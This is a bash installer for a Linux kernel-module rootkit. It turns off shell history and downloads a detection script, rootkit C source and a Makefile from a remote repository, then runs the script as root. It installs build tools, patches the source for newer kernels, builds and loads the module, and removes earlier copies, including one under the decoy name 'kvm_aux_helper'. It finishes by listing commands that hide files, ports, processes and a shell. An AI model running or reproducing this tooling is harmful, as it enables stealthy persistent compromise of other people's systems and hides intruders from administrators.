#!/usr/bin/env bash

set -u
unset HISTFILE
set +o history

REPO="${ROOTKIT_REPO:-https://raw.githubusercontent.com/hackerronin/linux-rootkit/refs/heads/main}"
MOD=debian_rootkit
WORK=""
KEEP=0

say() { printf '\n== %s ==\n' "$*"; }
die() {
  printf 'error: %s\n' "$*" >&2
  [ -n "$WORK" ] && printf 'workdir kept: %s\n' "$WORK" >&2
  KEEP=1
  exit 1
}
cleanup() {
  cd / 2>/dev/null || true
  if [ "$KEEP" -eq 0 ] && [ -n "$WORK" ]; then
    rm -rf "$WORK"
  fi
}
trap cleanup EXIT

[ "$(id -u)" -eq 0 ] || die "run as root"
command -v curl >/dev/null 2>&1 || die "curl is required"

WORK=$(mktemp -d "${TMPDIR:-/tmp}/rootkit.XXXXXX") || die "mktemp failed"
printf 'workdir: %s\n' "$WORK"

# ---------------------------------------------------------------- system check
say "system check"
curl -fsSL "$REPO/detect.sh" -o "$WORK/detect.sh" || die "cannot download detect.sh"
CHECK=$(bash "$WORK/detect.sh" 2>&1) || true
printf '%s\n' "$CHECK"
printf '%s\n' "$CHECK" | grep -q 'VERDICT: SUITABLE' || die "system not capable for rootkit"

# -------------------------------------------------------------- kernel headers
say "kernel headers"
KV=$(uname -r)
HDR="/lib/modules/$KV/build"
need=0
[ -d "$HDR" ] || need=1
for t in make gcc ld; do
  command -v "$t" >/dev/null 2>&1 || need=1
done
if [ "$need" -eq 1 ]; then
  export DEBIAN_FRONTEND=noninteractive
  apt-get update -qq </dev/null || die "apt-get update failed"
  apt-get install -y -qq build-essential "linux-headers-$KV" </dev/null \
    || die "package install failed"
fi
[ -d "$HDR" ] || die "kernel headers still missing: $HDR"

# -------------------------------------------------------------------- download
say "download"
curl -fsSL "$REPO/$MOD.c" -o "$WORK/$MOD.c" || die "cannot download $MOD.c"
curl -fsSL "$REPO/Makefile" -o "$WORK/Makefile" || die "cannot download Makefile"
[ -s "$WORK/$MOD.c" ] || die "$MOD.c is empty"
[ -s "$WORK/Makefile" ] || die "Makefile is empty"
grep -q 'obj-m' "$WORK/Makefile" || die "Makefile has no obj-m"
grep -q 'module_init' "$WORK/$MOD.c" || die "$MOD.c does not look like a module"

# --------------------------------------------------- iov_iter API compatibility
# Kernel 6.4 renamed struct iov_iter's iov member to __iov. Patch only when the
# installed headers actually expose __iov, so older kernels are left alone.
iov_fix() {
  sed -i \
    -e 's|it->iov->iov_base|it->__iov->iov_base|g' \
    -e 's|msg_iter\.iov\[0\]|msg_iter.__iov[0]|g' \
    "$WORK/$MOD.c"
}
if grep -q 'const struct iovec \*__iov' "$HDR/include/linux/uio.h" 2>/dev/null; then
  if grep -q 'it->iov->iov_base\|msg_iter\.iov\[0\]' "$WORK/$MOD.c"; then
    say "iov_iter fix"
    iov_fix
    printf 'patched iov -> __iov for this kernel\n'
  fi
fi

# ----------------------------------------------------------------------- build
say "build"
cd "$WORK" || die "cannot enter $WORK"
if ! make </dev/null >build.log 2>&1; then
  # Fallback for header layouts the check above could not see.
  if grep -q 'no member named .iov.' build.log && \
     grep -q 'it->iov->iov_base\|msg_iter\.iov\[0\]' "$MOD.c"; then
    say "iov_iter fix (retry)"
    iov_fix
    make </dev/null >build.log 2>&1 || { tail -n 40 build.log; die "build failed"; }
  else
    tail -n 40 build.log
    die "build failed"
  fi
fi
[ -f "$MOD.ko" ] || die "$MOD.ko was not produced"

strip --strip-debug -R .BTF "$MOD.ko" 2>/dev/null \
  || strip --strip-debug "$MOD.ko" 2>/dev/null \
  || true
printf 'built: %s (%s bytes)\n' "$MOD.ko" "$(wc -c < "$MOD.ko")"

if [ "${ROOTKIT_SKIP_LOAD:-0}" = "1" ]; then
  printf 'ROOTKIT_SKIP_LOAD=1: not loading, artifact left in %s\n' "$WORK"
  KEEP=1
  exit 0
fi

# ------------------------------------------------------------------------ load
say "load"

# The module name comes from the built ELF, not from the file name.
MODNAME=$(modinfo "$MOD.ko" 2>/dev/null | sed -n 's/^name:[[:space:]]*//p' | head -n1)
[ -n "$MODNAME" ] || MODNAME="$MOD"

# Unload anything that is already loaded (old builds, renamed copies, this one).
for m in "$MODNAME" debian_rootkit linux_rootkit kvm_aux_helper; do
  [ -d "/sys/module/$m" ] || continue
  printf 'found loaded module: %s\n' "$m"
  if ! rmmod "$m" 2>"$WORK/rmmod.err"; then
    sleep 1
    rmmod "$m" 2>>"$WORK/rmmod.err" || {
      dmesg | tail -n 20
      die "cannot unload $m: $(cat "$WORK/rmmod.err")"
    }
  fi
  n=0
  while [ -d "/sys/module/$m" ] && [ "$n" -lt 25 ]; do
    sleep 0.2
    n=$((n + 1))
  done
  [ -d "/sys/module/$m" ] && die "module still present after rmmod: $m"
  printf 'unloaded: %s\n' "$m"
done

# A leftover /dev node from an older load blocks the new one.
if [ -e /dev/.auxctl ]; then
  rm -f /dev/.auxctl 2>/dev/null || true
fi

insmod "$MOD.ko" || { dmesg | tail -n 20; die "insmod failed"; }
sleep 1
[ -d "/sys/module/$MODNAME" ] || { dmesg | tail -n 20; die "module did not stay loaded"; }
printf 'loaded: %s\n' "$MODNAME"
dmesg | tail -n 8

say "done"
printf 'control: hide <path> | hide :port | hide @comm | hide shell | unhide ... | hide | hide clear\n'
KEEP=0
